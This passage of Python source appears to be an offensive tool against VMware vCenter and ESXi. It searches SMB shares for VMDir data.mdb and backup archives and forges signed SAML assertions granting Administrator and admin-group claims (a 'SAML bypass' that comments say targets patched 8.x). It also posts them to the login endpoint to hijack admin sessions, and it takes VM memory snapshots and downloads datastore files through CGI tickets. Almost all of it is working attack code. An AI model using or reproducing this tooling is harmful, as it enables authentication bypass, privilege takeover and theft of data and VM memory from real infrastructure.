    """Return list of (moref, name) for any disconnected HostSystem objects."""
    import requests as req
    req.packages.urllib3.disable_warnings()
    etree = _need('lxml.etree', 'lxml')
    hdrs  = {'Content-Type': 'text/xml; charset=UTF-8',
              'SOAPAction': 'urn:vim25/8.0.3.0',
              'Cookie': f'vmware_soap_session={vim_cookie}'}
    try:
        # Step 1: create a ContainerView for all HostSystem objects
        r = req.post(f'https://{target}/sdk', verify=False, timeout=10, headers=hdrs,
                     data=b'''<?xml version="1.0"?><soapenv:Envelope
 xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:vim25="urn:vim25">
  <soapenv:Body><vim25:CreateContainerView>
    <vim25:_this type="ViewManager">ViewManager</vim25:_this>
    <vim25:container type="Folder">group-d1</vim25:container>
    <vim25:type>HostSystem</vim25:type>
    <vim25:recursive>true</vim25:recursive>
  </vim25:CreateContainerView></soapenv:Body></soapenv:Envelope>''')
        if r.status_code != 200:
            return []
        root      = etree.fromstring(r.content)
        view_el   = root.find('.//{urn:vim25}returnval')
        if view_el is None:
            return []
        view_moref = view_el.text or ''

        # Step 2: query name + connectionState via the container view
        body2 = f'''<?xml version="1.0"?><soapenv:Envelope
 xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
 xmlns:vim25="urn:vim25" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <soapenv:Body><vim25:RetrieveProperties>
    <vim25:_this type="PropertyCollector">propertyCollector</vim25:_this>
    <vim25:specSet>
      <vim25:propSet>
        <vim25:type>HostSystem</vim25:type>
        <vim25:pathSet>name</vim25:pathSet>
        <vim25:pathSet>runtime.connectionState</vim25:pathSet>
      </vim25:propSet>
      <vim25:objectSet>
        <vim25:obj type="ContainerView">{view_moref}</vim25:obj>
        <vim25:skip>true</vim25:skip>
        <vim25:selectSet xsi:type="vim25:TraversalSpec">
          <vim25:type>ContainerView</vim25:type>
          <vim25:path>view</vim25:path>
          <vim25:skip>false</vim25:skip>
        </vim25:selectSet>
      </vim25:objectSet>
    </vim25:specSet>
  </vim25:RetrieveProperties></soapenv:Body></soapenv:Envelope>'''
        r2   = req.post(f'https://{target}/sdk', data=body2.encode(),
                        headers=hdrs, verify=False, timeout=10)
        if r2.status_code != 200:
            return []
        root2  = etree.fromstring(r2.content)
        result = []
        for rv in root2.findall('.//{urn:vim25}returnval'):
            obj = rv.find('{urn:vim25}obj')
            if obj is None or obj.get('type') != 'HostSystem':
                continue
            moref = obj.text or ''
            name, state = '', ''
            for ps in rv.findall('{urn:vim25}propSet'):
                n = ps.findtext('{urn:vim25}name')
                v = ps.findtext('{urn:vim25}val') or ''
                if n == 'name':
                    name = v
                elif n == 'runtime.connectionState':
                    state = v
            if state in ('disconnected', 'notResponding'):
                result.append((moref, name))
        return result
    except Exception:
        pass
    return []


def soap_reconnect_host(target: str, vim_cookie: str, host_moref: str,
                        timeout: int = 120) -> bool:
    """Reconnect a disconnected ESXi host to vCenter. Returns True on success."""
    import requests as req
    req.packages.urllib3.disable_warnings()
    body = f'''<?xml version="1.0" encoding="UTF-8"?>
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
                  xmlns:vim25="urn:vim25">
  <soapenv:Body>
    <vim25:ReconnectHost_Task>
      <vim25:_this type="HostSystem">{host_moref}</vim25:_this>
    </vim25:ReconnectHost_Task>
  </soapenv:Body>
</soapenv:Envelope>'''
    hdrs = {'Content-Type': 'text/xml; charset=UTF-8',
             'SOAPAction': 'urn:vim25/8.0.3.0',
             'Cookie': f'vmware_soap_session={vim_cookie}'}
    try:
        r = req.post(f'https://{target}/sdk', data=body.encode(),
                     headers=hdrs, verify=False, timeout=10)
        if r.status_code == 200:
            etree = _need('lxml.etree', 'lxml')
            root  = etree.fromstring(r.content)
            val   = root.find('.//{urn:vim25}returnval')
            if val is not None:
                task_moref = val.text or ''
                return soap_wait_for_task(target, vim_cookie, task_moref,
                                          timeout=timeout)
    except Exception:
        pass
    return False


def soap_remove_all_snapshots(target: str, vim_cookie: str, vm_moref: str,
                              verbose=False) -> bool:
    """Remove all snapshots from a VM via SOAP (consolidates disk)."""
    import requests as req
    req.packages.urllib3.disable_warnings()
    body = f'''<?xml version="1.0" encoding="UTF-8"?>
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
                  xmlns:vim25="urn:vim25">
  <soapenv:Body>
    <vim25:RemoveAllSnapshots_Task>
      <vim25:_this type="VirtualMachine">{vm_moref}</vim25:_this>
      <vim25:consolidate>true</vim25:consolidate>
    </vim25:RemoveAllSnapshots_Task>
  </soapenv:Body>
</soapenv:Envelope>'''
    try:
        r = req.post(
            f'https://{target}/sdk',
            data=body.encode(),
            headers={
                'Content-Type': 'text/xml; charset=UTF-8',
                'SOAPAction': 'urn:vim25/8.0.3.0',
                'Cookie': f'vmware_soap_session={vim_cookie}',
            },
            verify=False, timeout=30,
        )
        if r.status_code == 200:
            if verbose:
                print('[v] RemoveAllSnapshots_Task accepted')
            return True
    except Exception as e:
        if verbose:
            print(f'[v] RemoveAllSnapshots error: {e}')
    return False


def soap_create_snapshot(target: str, vim_cookie: str, vm_moref: str,
                          verbose=False) -> str:
    """Create a memory snapshot via SOAP. Returns task MOREF or ''."""
    import requests as req
    req.packages.urllib3.disable_warnings()
    etree = _need('lxml.etree', 'lxml')

    body = _CREATE_SNAP_TMPL.replace('{vm_moref}', vm_moref)
    try:
        r = req.post(
            f'https://{target}/sdk',
            data=body.encode(),
            headers={
                'Content-Type': 'text/xml; charset=UTF-8',
                'SOAPAction': 'urn:vim25/8.0.3.0',
                'Cookie': f'vmware_soap_session={vim_cookie}',
            },
            verify=False,
            timeout=30,
        )
        if verbose:
            print(f'[v] CreateSnapshot_Task HTTP {r.status_code}')
        if r.status_code == 200:
            root   = etree.fromstring(r.content)
            ns     = {'v': _VIM_NS}
            task   = root.find('.//v:returnval', ns)
            if task is not None:
                return task.text or ''
    except Exception as e:
        if verbose:
            print(f'[v] SOAP CreateSnapshot error: {e}')
    return ''


# ─── ESXi direct-download helpers ──────────────────────────────────────────────

def soap_get_host_name(target: str, vim_cookie: str, host_moref: str,
                       verbose=False) -> str:
    """Resolve a HostSystem MoRef to its hostname/IP via SOAP PropertyCollector."""
    import requests as req
    req.packages.urllib3.disable_warnings()
    etree = _need('lxml.etree', 'lxml')
    body = f'''<?xml version="1.0" encoding="UTF-8"?>
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
                  xmlns:vim25="urn:vim25">
  <soapenv:Body>
    <vim25:RetrievePropertiesEx>
      <vim25:_this type="PropertyCollector">propertyCollector</vim25:_this>
      <vim25:specSet>
        <vim25:propSet>
          <vim25:type>HostSystem</vim25:type>
          <vim25:pathSet>name</vim25:pathSet>
        </vim25:propSet>
        <vim25:objectSet>
          <vim25:obj type="HostSystem">{host_moref}</vim25:obj>
        </vim25:objectSet>
      </vim25:specSet>
      <vim25:options/>
    </vim25:RetrievePropertiesEx>
  </soapenv:Body>
</soapenv:Envelope>'''
    try:
        r = req.post(f'https://{target}/sdk', data=body.encode(),
                     headers={'Content-Type': 'text/xml; charset=UTF-8',
                              'SOAPAction': 'urn:vim25/8.0.3.0',
                              'Cookie': f'vmware_soap_session={vim_cookie}'},
                     verify=False, timeout=15)
        if r.status_code == 200:
            ns = {'v': _VIM_NS}
            root = etree.fromstring(r.content)
            for prop in root.findall('.//v:propSet', ns):
                if prop.findtext('v:name', namespaces=ns) == 'name':
                    return prop.findtext('v:val', default='', namespaces=ns)
    except Exception as e:
        if verbose:
            print(f'[v] soap_get_host_name error: {e}')
    return ''


def soap_acquire_cgi_ticket(target: str, vim_cookie: str, url: str,
                            verbose=False, method: str = 'httpGet') -> str:
    """Acquire a one-time CGI ticket for direct ESXi datastore access.
    Ticket is method-specific: httpGet for GET, httpHead for HEAD."""
    import requests as req
    req.packages.urllib3.disable_warnings()
    etree = _need('lxml.etree', 'lxml')
    url_escaped = url.replace('&', '&amp;')
    body = f'''<?xml version="1.0" encoding="UTF-8"?>
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
                  xmlns:vim25="urn:vim25"
                  xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <soapenv:Body>
    <vim25:AcquireGenericServiceTicket>
      <vim25:_this type="SessionManager">SessionManager</vim25:_this>
      <vim25:spec xsi:type="vim25:SessionManagerHttpServiceRequestSpec">
        <vim25:method>{method}</vim25:method>
        <vim25:url>{url_escaped}</vim25:url>
      </vim25:spec>
    </vim25:AcquireGenericServiceTicket>
  </soapenv:Body>
</soapenv:Envelope>'''
    try:
        r = req.post(f'https://{target}/sdk', data=body.encode(),
                     headers={'Content-Type': 'text/xml; charset=UTF-8',
                              'SOAPAction': 'urn:vim25/8.0.3.0',
                              'Cookie': f'vmware_soap_session={vim_cookie}'},
                     verify=False, timeout=15)
        if r.status_code == 200:
            ns = {'v': _VIM_NS}
            root = etree.fromstring(r.content)
            ticket_id = root.findtext('.//v:returnval/v:id', namespaces=ns)
            if ticket_id:
                return ticket_id.strip()
    except Exception as e:
        if verbose:
            print(f'[v] AcquireGenericServiceTicket error: {e}')
    return ''


class _CGITicketSession:
    """Session-like wrapper for ESXi /folder/ access via CGI tickets.

    Each HTTP request auto-acquires a one-time CGI ticket from vCenter.
    Thread-safe: uses stateless requests.head/get, not a shared Session.
    """

    def __init__(self, vc_target, vim_cookie, verbose=False):
        self.vc_target = vc_target
        self.vim_cookie = vim_cookie
        self.verbose = verbose

    def _do(self, method, url, **kw):
        import requests as _r
        http_method = {'head': 'httpHead', 'get': 'httpGet'}.get(method, 'httpGet')
        ticket = soap_acquire_cgi_ticket(
            self.vc_target, self.vim_cookie, url, self.verbose, method=http_method)
        if not ticket:
            raise RuntimeError('ESXi CGI ticket acquisition failed')
        kw.pop('auth', None)
        kw['verify'] = False
        kw['cookies'] = {'vmware_cgi_ticket': ticket}
        return getattr(_r, method)(url, **kw)

    def head(self, url, **kw):
        return self._do('head', url, **kw)

    def get(self, url, **kw):
        return self._do('get', url, **kw)


# ─── data.mdb discovery ────────────────────────────────────────────────────────

_WANTED = {'database_full_backup.tar.gz', 'lotus_backup.tar.gz', 'config_files.tar.gz'}

def _is_target(name: str) -> bool:
    n = name.lower()
    return n == 'data.mdb' or n in _WANTED


def discover_local(path: str) -> list:
    root = Path(path)
    if not root.exists():
        sys.exit(f'[-] Path not found: {path}')
    if root.is_file():
        return [root]
    hits = [p for p in root.rglob('*') if p.is_file() and _is_target(p.name)]
    if not hits:
        sys.exit(f'[-] No data.mdb or .tar.gz found under {path}')
    return hits


def discover_smb(t: str, user: str, password: str, domain: str) -> list:
    SMBConnection = _need('impacket.smbconnection', 'impacket.smbconnection', attr='SMBConnection')

    # Parse target: \\host\share[\subpath], //host/share[/subpath], or bare host/IP
    host = share = subpath = None
    m = re.match(r'^[/\\]{2}([^/\\]+)[/\\]([^/\\]+)(?:[/\\](.*))?$', t.strip())
    if m:
        host    = m.group(1)
        share   = m.group(2)
        subpath = (m.group(3) or '').replace('/', '\\').rstrip('\\')
    else:
        host = t

    smb = SMBConnection(host, host, timeout=10)
    smb.login(user or '', password or '', domain or '')

    tmp   = Path(tempfile.mkdtemp(prefix='rav_smb_'))
    found = []
    _SKIP = {'IPC$', 'ADMIN$', 'SYSVOL', 'NETLOGON', 'print$', 'PRINT$'}

    def _walk(sh, start=''):
        try:
            pattern = f'{start}\\*' if start else '\\*'
            for e in smb.listPath(sh, pattern):
                name = e.get_longname()
                if name in ('.', '..'): continue
                full = f'{start}\\{name}' if start else name
                if e.is_directory():
                    _walk(sh, full)
                elif _is_target(name):
                    print(f'[+] Found \\\\{host}\\{sh}\\{full}')
                    local = tmp / f'{sh}_{full}'.replace('\\', '_')
                    with open(local, 'wb') as fh:
                        smb.getFile(sh, full, fh.write)
                    found.append(local)
        except Exception:
            pass

    if share:
        _walk(share, subpath)
    else:
        try:
            shares = [s['shi1_netname'].rstrip('\x00') for s in smb.listShares()]
        except Exception as e:
            sys.exit(f'[-] Share enumeration failed on {host}: {e}')
        for sh in shares:
            if sh in _SKIP: continue
            _walk(sh)

    smb.logoff()
    return found


def resolve_mdb(paths: list, work_dir: Path) -> Path:
    mdbs, archives = [], []
    for p in paths:
        if p.name.lower() == 'data.mdb':
            mdbs.append(p)
        else:
            archives.append(p)

    for arc in archives:
        # Try as tar first; fall back to plain gzip (some backups are .gz-only
        # despite a .tar.gz extension — lotus_backup.tar.gz is a known example)
        try:
            with tarfile.open(arc) as tf:
                for m in tf.getmembers():
                    if m.name.endswith('data.mdb'):
                        m.name = Path(m.name).name
                        tf.extract(m, path=work_dir)
                        mdbs.append(work_dir / m.name)
                        break
        except Exception:
            if arc.suffix in ('.gz', '.tgz'):
                import gzip as _gz
                try:
                    out = work_dir / (arc.stem if arc.stem != arc.name else 'data.mdb')
                    with _gz.open(arc, 'rb') as f_in, open(out, 'wb') as f_out:
                        f_out.write(f_in.read())
                    mdbs.append(out)
                except Exception:
                    pass

    if not mdbs:
        sys.exit('[-] No data.mdb found.')

    return max(mdbs, key=lambda p: p.stat().st_size)


# ─── SAML bypass ───────────────────────────────────────────────────────────────

def _tls_ctx():
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode    = ssl.CERT_NONE
    return ctx


def get_vcenter_hostname(target: str) -> str:
    try:
        from cryptography.x509 import load_der_x509_certificate
        from cryptography.x509.oid import NameOID
        s = socket.socket()
        s.connect((target, 443))
        s = _tls_ctx().wrap_socket(s, server_hostname=target)
        der = s.getpeercert(True)
        s.close()
        x509 = load_der_x509_certificate(der)
        attrs = x509.subject.get_attributes_for_oid(NameOID.COMMON_NAME)
        return attrs[0].value if attrs else target
    except Exception:
        return target


def get_saml_authn_request(target: str, verbose: bool = False):
    """Return (authn_id, relay_state) from vCenter's SSO initiation redirect."""
    import requests as req
    req.packages.urllib3.disable_warnings()
    try:
        r = req.get(f'https://{target}/ui/login', allow_redirects=False,
                    verify=False, timeout=10)
        if r.status_code == 302:
            loc = r.headers.get('location', '')
            if verbose and 'RelayState=' not in loc:
                print('[v] /ui/login redirect carries no RelayState — posting without it')
            relay = urllib.parse.unquote(
                re.search(r'RelayState=([^&]+)', loc).group(1)
            ) if re.search(r'RelayState=([^&]+)', loc) else ''
            m = re.search(r'SAMLRequest=([^&]+)', loc)
            if m:
                compressed = base64.b64decode(urllib.parse.unquote(m.group(1)))
                xml_bytes  = zlib.decompress(compressed, -8)
                etree = _need('lxml.etree', 'lxml')
                root  = etree.fromstring(xml_bytes)
                return root.get('ID', '_default'), relay
        elif verbose:
            # nginx serves a 200 "vSphere Client service has stopped working" page
            # while vsphere-ui is down or still starting — not an SSO redirect.
            print(f'[v] /ui/login → HTTP {r.status_code} (no SSO redirect; '
                  f'vsphere-ui may be down or still starting)')
    except Exception:
        pass
    return '_default', ''


def build_and_sign_saml(target: str, hostname: str, domain: str,
                         key_pem: str, cert1_pem: str, cert2_pem: str,
                         authn_id: str) -> bytes:
    from datetime import datetime, timezone, timedelta
    etree     = _need('lxml.etree', 'lxml')
    XMLSigner = _need('signxml', 'signxml', attr='XMLSigner')

    now    = datetime.now(timezone.utc)
    before = (now - timedelta(days=30)).strftime('%Y-%m-%dT%H:%M:%SZ')
    after  = (now + timedelta(days=30)).strftime('%Y-%m-%dT%H:%M:%SZ')
    now_s  = now.strftime('%Y-%m-%dT%H:%M:%SZ')

    xml = (SAML_TEMPLATE
           .replace('$VCENTER_IP',   target)
           .replace('$VCENTER',      hostname)
           .replace('$DOMAIN_UPPER', domain.upper())
           .replace('$DOMAIN',       domain)
           .replace('$ID',           authn_id)
           .replace('$ISSUEINSTANT', now_s)
           .replace('$NOT_BEFORE',   before)
           .replace('$NOT_AFTER',    after))

    root         = etree.fromstring(xml.encode(), parser=etree.XMLParser(remove_blank_text=True))
    assertion_id = root.find('{urn:oasis:names:tc:SAML:2.0:assertion}Assertion').get('ID')

    signer = XMLSigner(c14n_algorithm='http://www.w3.org/2001/10/xml-exc-c14n#')
    signed = signer.sign(root, reference_uri=assertion_id,
                         key=key_pem, cert=[c for c in [cert1_pem, cert2_pem] if c])
    return etree.tostring(signed, xml_declaration=True, encoding='UTF-8', pretty_print=False)


def build_and_sign_saml_idp_initiated(target: str, hostname: str, domain: str,
                                      key_pem: str, cert1_pem: str,
                                      cert2_pem: str) -> bytes:
    """IdP-initiated variant: no InResponseTo, no RelayState.

    Bypasses the SP-initiated back-channel lookup on patched vCenter 8.x because
    the ACS cannot correlate the assertion to a pending AuthnRequest.
    NOTE: on 8.0.3 the ACS still returns 302 but hasUserSession may be False
    if back-channel issuance validation is enforced.  Use password_sso_login as
    the authoritative fallback on patched instances.
    """
    import uuid as _uuid
    from datetime import datetime, timezone, timedelta
    etree     = _need('lxml.etree', 'lxml')
    XMLSigner = _need('signxml', 'signxml', attr='XMLSigner')

    now       = datetime.now(timezone.utc)
    before    = (now - timedelta(minutes=5)).strftime('%Y-%m-%dT%H:%M:%S.000Z')
    after     = (now + timedelta(hours=8)).strftime('%Y-%m-%dT%H:%M:%S.000Z')
    now_s     = now.strftime('%Y-%m-%dT%H:%M:%S.000Z')
    assert_id = f'_{_uuid.uuid4().hex}'
    resp_id   = f'_{_uuid.uuid4().hex}'
    domain_up = domain.upper()

    xml = f"""<?xml version="1.0" encoding="UTF-8"?>
<saml2p:Response xmlns:saml2p="urn:oasis:names:tc:SAML:2.0:protocol"
    Destination="https://{target}/ui/saml/websso/sso"
    ID="{resp_id}" IssueInstant="{now_s}" Version="2.0">
  <saml2:Issuer xmlns:saml2="urn:oasis:names:tc:SAML:2.0:assertion"
      >https://{hostname}/websso/SAML2/Metadata/{domain}</saml2:Issuer>
  <saml2p:Status>
    <saml2p:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/>
  </saml2p:Status>
  <saml2:Assertion xmlns:saml2="urn:oasis:names:tc:SAML:2.0:assertion"
      xmlns:xsd="http://www.w3.org/2001/XMLSchema"
      xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
      ID="{assert_id}" IssueInstant="{now_s}" Version="2.0">
    <saml2:Issuer Format="urn:oasis:names:tc:SAML:2.0:nameid-format:entity"
        >https://{hostname}/websso/SAML2/Metadata/{domain}</saml2:Issuer>
    <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#" Id="placeholder"/>
    <saml2:Subject>
      <saml2:NameID Format="http://schemas.xmlsoap.org/claims/UPN"
          >Administrator@{domain_up}</saml2:NameID>
      <saml2:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <saml2:SubjectConfirmationData NotOnOrAfter="{after}"
            Recipient="https://{target}/ui/saml/websso/sso"/>
      </saml2:SubjectConfirmation>
    </saml2:Subject>
    <saml2:Conditions NotBefore="{before}" NotOnOrAfter="{after}">
      <saml2:ProxyRestriction Count="10"/>
      <saml2:AudienceRestriction>
        <saml2:Audience>https://{target}/ui/saml/websso/metadata</saml2:Audience>
      </saml2:AudienceRestriction>
    </saml2:Conditions>
    <saml2:AuthnStatement AuthnInstant="{now_s}"
        SessionIndex="{assert_id}" SessionNotOnOrAfter="{after}">
      <saml2:AuthnContext>
        <saml2:AuthnContextClassRef
            >urn:oasis:names:tc:SAML:2.0:ac:classes:PasswordProtectedTransport</saml2:AuthnContextClassRef>
      </saml2:AuthnContext>
    </saml2:AuthnStatement>
    <saml2:AttributeStatement>
      <saml2:Attribute FriendlyName="userPrincipalName"
          Name="http://schemas.xmlsoap.org/claims/UPN"
          NameFormat="urn:oasis:names:tc:SAML:2.0:attrname-format:uri">
        <saml2:AttributeValue xsi:type="xsd:string">Administrator@{domain_up}</saml2:AttributeValue>
      </saml2:Attribute>
      <saml2:Attribute FriendlyName="Groups"
          Name="http://rsa.com/schemas/attr-names/2009/01/GroupIdentity"
          NameFormat="urn:oasis:names:tc:SAML:2.0:attrname-format:uri">
        <saml2:AttributeValue xsi:type="xsd:string">{domain}\\Users</saml2:AttributeValue>
        <saml2:AttributeValue xsi:type="xsd:string">{domain}\\Administrators</saml2:AttributeValue>
        <saml2:AttributeValue xsi:type="xsd:string">{domain}\\CAAdmins</saml2:AttributeValue>
        <saml2:AttributeValue xsi:type="xsd:string">{domain}\\SystemConfiguration.Administrators</saml2:AttributeValue>
        <saml2:AttributeValue xsi:type="xsd:string">{domain}\\LicenseService.Administrators</saml2:AttributeValue>
        <saml2:AttributeValue xsi:type="xsd:string">{domain}\\Everyone</saml2:AttributeValue>
      </saml2:Attribute>
      <saml2:Attribute FriendlyName="Subject Type"
          Name="http://vmware.com/schemas/attr-names/2011/07/isSolution"
          NameFormat="urn:oasis:names:tc:SAML:2.0:attrname-format:uri">
        <saml2:AttributeValue xsi:type="xsd:string">false</saml2:AttributeValue>
      </saml2:Attribute>
    </saml2:AttributeStatement>
  </saml2:Assertion>
</saml2p:Response>"""

    root = etree.fromstring(xml.encode(), parser=etree.XMLParser(remove_blank_text=True))
    signer = XMLSigner(c14n_algorithm='http://www.w3.org/2001/10/xml-exc-c14n#')
    signed = signer.sign(root, reference_uri=assert_id,
                         key=key_pem, cert=[c for c in [cert1_pem, cert2_pem] if c])
    return etree.tostring(signed, xml_declaration=True, encoding='UTF-8', pretty_print=False)


def password_sso_login(target: str, username: str, password: str,
                       domain: str = 'vsphere.local') -> tuple:
    """Authenticate via SSO using username+password (castle Basic auth).

    Uses the real castle SSO flow:
      GET /ui/login -> SSO redirect -> POST CastleAuthorization:Basic -> SAMLResponse -> ACS
    Returns (cookie_name, cookie_value, session) with a real authenticated session.
    Works on all vCenter versions regardless of SAML assertion back-channel checks.
    """
    import requests as req
    import re, base64 as _b64, urllib.parse as _up, zlib as _zl
    req.packages.urllib3.disable_warnings()
    s = req.Session()
    s.verify = False

    # 1. Get the SSO redirect URL from /ui/login
    r1 = s.get(f'https://{target}/ui/login', allow_redirects=False, timeout=10)
    sso_loc = r1.headers.get('Location', '')
    if not sso_loc:
        raise RuntimeError('No SSO redirect from /ui/login')

    # 2. GET SSO login page (builds a CastleSession)
    r2 = s.get(sso_loc, allow_redirects=True, timeout=10)

    # Extract relay state if present
    relay_state = ''
    m_rs = re.search(r'RelayState=([^&\s]+)', sso_loc)
    if m_rs:
        relay_state = _up.unquote(m_rs.group(1))

    # 3. POST Basic credentials as CastleAuthorization
    creds_b64 = _b64.b64encode(f'{username}@{domain}:{password}'.encode()).decode()
    post_url = r2.url
    sep = '&' if '?' in post_url else '?'
    r3 = s.post(
        post_url + sep + 'passwordSupplied=1',
        data=f'CastleAuthorization=Basic%20{_up.quote(creds_b64)}',
        headers={'Content-Type': 'application/x-www-form-urlencoded'},
        allow_redirects=False,
        timeout=15,
    )
    if r3.status_code not in (200,) or 'SAMLResponse' not in r3.text:
        raise RuntimeError(
            f'SSO Basic auth failed (HTTP {r3.status_code}); '
            'check username/password and domain'
        )

    # 4. Extract SAMLResponse and post to ACS
    sr = re.search(r'name=["\']SAMLResponse["\'].*?value=["\']([^"\']+)["\']',
                   r3.text, re.S)
    rs = re.search(r'name=["\']RelayState["\'].*?value=["\']([^"\']*)["\']',
                   r3.text, re.S)
    saml_b64 = sr.group(1).replace('\n', '').replace('\r', '').replace(' ', '')
    if rs:
        relay_state = rs.group(1)

    r4 = s.post(
        f'https://{target}/ui/saml/websso/sso',
        data={'SAMLResponse': saml_b64, 'RelayState': relay_state},
        allow_redirects=True,
        timeout=15,
    )

    # 5. Return session (same interface as saml_login)
    for name in ('VSPHERE-UI-JSESSIONID', 'VSPHERE-CLIENT-SESSION-ID'):
        value = s.cookies.get(name)
        if value:
            return name, value, s

    raise RuntimeError(f'No session cookie after SSO Basic auth (final URL: {r4.url})')


def saml_login(target: str, signed_xml: bytes, relay_state: str = '') -> tuple:
    import requests as req
    req.packages.urllib3.disable_warnings()
    s = req.Session()
    s.verify = False
    post_data = {'SAMLResponse': base64.encodebytes(signed_xml)}
    if relay_state:
        post_data['RelayState'] = relay_state
    r = s.post(
        f'https://{target}/ui/saml/websso/sso',
        data=post_data,
        allow_redirects=True,
        timeout=15,
    )
    s._acs_final_url = r.url

    # Extract JSESSIONID from the session's cookie jar
    for name in ('VSPHERE-UI-JSESSIONID', 'VSPHERE-CLIENT-SESSION-ID'):
        value = s.cookies.get(name)
        if value:
            return name, value, s

    # Fall back to parsing Set-Cookie header from the initial response
    # (in case the session didn't capture it due to redirect chain)
    set_cookie = ''
    for resp in getattr(r, 'history', [r]):
        set_cookie += resp.headers.get('Set-Cookie', '') + ' '
    set_cookie += r.headers.get('Set-Cookie', '')

    for name in ('VSPHERE-UI-JSESSIONID', 'VSPHERE-CLIENT-SESSION-ID'):
        m = re.search(rf'{name}=([^;]+)', set_cookie)
        if m:
            print(f'[+] Admin session established  ({name})')
            s.cookies.set(name, m.group(1), domain=target, path='/ui')
            return name, m.group(1), s

    # Raise instead of sys.exit so the caller's fallback auth paths stay reachable.
    raise RuntimeError(f'No session cookie in SAML response (final URL: {r.url})')


def _verify_ui_session(target: str, ui_session, verbose: bool = False):
    """Judge whether a UI session is truly authenticated.  Returns (user, verdict).

    verdict:
      'h5'              h5-config says hasUserSession:true — authoritative
      'unauthenticated' h5-config says hasUserSession:false (even if cookies were set)
      'cookie'          VSPHERE-USERNAME cookie present, but h5-config was
                        unreachable or returned non-JSON (404 HTML on some
                        deployments) — best-effort, not fully verified
      'unknown'         no VSPHERE-USERNAME and h5-config unavailable

    A Tomcat JSESSIONID is never proof: it is issued even when the ACS bounces the
    assertion.  VSPHERE-USERNAME proves the assertion validated, but a missing or
    stale RelayState can still leave the UI session unauthenticated, so h5-config
    is authoritative whenever it answers.
    """
    import requests as _req
    _req.packages.urllib3.disable_warnings()
    try:
        cookie_user = urllib.parse.unquote(ui_session.cookies.get('VSPHERE-USERNAME') or '')
    except Exception:
        cookie_user = ''

    h5 = None
    try:
        r = _req.get(f'https://{target}/ui/config/h5-config',
                     params={'debug': 'false'}, verify=False, timeout=10,
                     cookies=ui_session.cookies)
        if r.ok and 'json' in (r.headers.get('Content-Type') or '').lower():
            h5 = r.json()
        elif verbose:
            print(f'[v] h5-config: HTTP {r.status_code} {r.text[:60]!r}')
    except Exception as e:
        if verbose:
            print(f'[v] h5-config check failed: {e}')

    if h5 is not None:
        if h5.get('hasUserSession'):
            return (h5.get('userName') or cookie_user or 'unknown'), 'h5'
        return '', 'unauthenticated'
    if cookie_user:
        return cookie_user, 'cookie'
    return '', 'unknown'


def _report_session(label: str, user: str, verdict: str, ui_session=None) -> bool:
    """Print a session verdict; True when the session is worth handing out."""
    landed = getattr(ui_session, '_acs_final_url', '') if ui_session else ''
    where = f' (ACS landed on {landed})' if landed else ''
    if verdict == 'h5':
        print(f'[+] {label} authenticated as: {user}  (hasUserSession=true)')
        return True
    if verdict == 'cookie':
        print(f'[+] {label} session as: {user}  (VSPHERE-USERNAME set; '
              f'h5-config unavailable — not fully verified)')
        return True
    if verdict == 'unauthenticated':
        print(f'[-] {label}: hasUserSession=false — cookies were set but the UI '
              f'is not logged in{where}')
        return False
    print(f'[-] {label}: no authenticated user on the session{where}')
    return False


def saml_login_sp_initiated(target: str, signed_xml: bytes,
                             verbose: bool = False) -> tuple:
    """Post a forged SAML assertion using a REAL SP-initiated relay state.

    The vsphere-ui LogonProcessorImpl requires a relay state that matches
    an entry in its RequestCache (populated when the UI initiates an SSO
    request).  Posting with an empty relay state causes an 'Invalid relay
    state' redirect that prevents Spring Security from marking the session
    as authenticated — even though the SAML signature itself validates.

    This function:
      1. GETs /ui/login on a fresh session so vsphere-ui creates a Tomcat
         session, stores the relay state in RequestCache, and redirects to
         castle SSO.
      2. Captures both the JSESSIONID cookie and the relay state from the
         302 Location header (without following the SSO redirect).
      3. POSTs the forged SAMLResponse to the ACS on the SAME session so
         the RequestCache lookup succeeds.

    Returns (cookie_name, cookie_value, requests.Session).
    """
    import requests as req
    req.packages.urllib3.disable_warnings()

    s = req.Session()
    s.verify = False

    # Step 1: prime the RequestCache and capture relay state
    r1 = s.get(f'https://{target}/ui/login', allow_redirects=False, timeout=10)
    loc = r1.headers.get('Location', '')
    if verbose:
        print(f'[v] /ui/login → {r1.status_code}  Location: {loc[:120]}')

    relay_state = ''
    m_rs = re.search(r'RelayState=([^&\s]+)', loc)
    if m_rs:
        relay_state = urllib.parse.unquote(m_rs.group(1))
    if verbose:
        print(f'[v] Relay state: {relay_state[:60]}')

    if not relay_state:
        raise RuntimeError('Could not extract relay state from /ui/login redirect')

    # Step 2: POST forged SAMLResponse on the SAME session (preserves JSESSIONID)
    saml_b64 = base64.encodebytes(signed_xml).decode()
    r2 = s.post(
        f'https://{target}/ui/saml/websso/sso',
        data={'SAMLResponse': saml_b64, 'RelayState': relay_state},
        allow_redirects=True,
        timeout=15,
    )
    s._acs_final_url = r2.url
    if verbose:
        print(f'[v] ACS POST → {r2.status_code}  final URL: {r2.url}')

    for name in ('VSPHERE-UI-JSESSIONID', 'VSPHERE-CLIENT-SESSION-ID'):
        value = s.cookies.get(name)
        if value:
            return name, value, s

    set_cookie = ''
    for resp in getattr(r2, 'history', [r2]):
        set_cookie += resp.headers.get('Set-Cookie', '') + ' '
    set_cookie += r2.headers.get('Set-Cookie', '')

    for name in ('VSPHERE-UI-JSESSIONID', 'VSPHERE-CLIENT-SESSION-ID'):
        m = re.search(rf'{name}=([^;]+)', set_cookie)
        if m:
            s.cookies.set(name, m.group(1), domain=target, path='/ui')
            return name, m.group(1), s

    raise RuntimeError(f'No session cookie after SP-initiated SAML login (final URL: {r2.url})')


def saml_login_sol_user(target: str, sol_key_pem: str, sol_cert_pem: str,
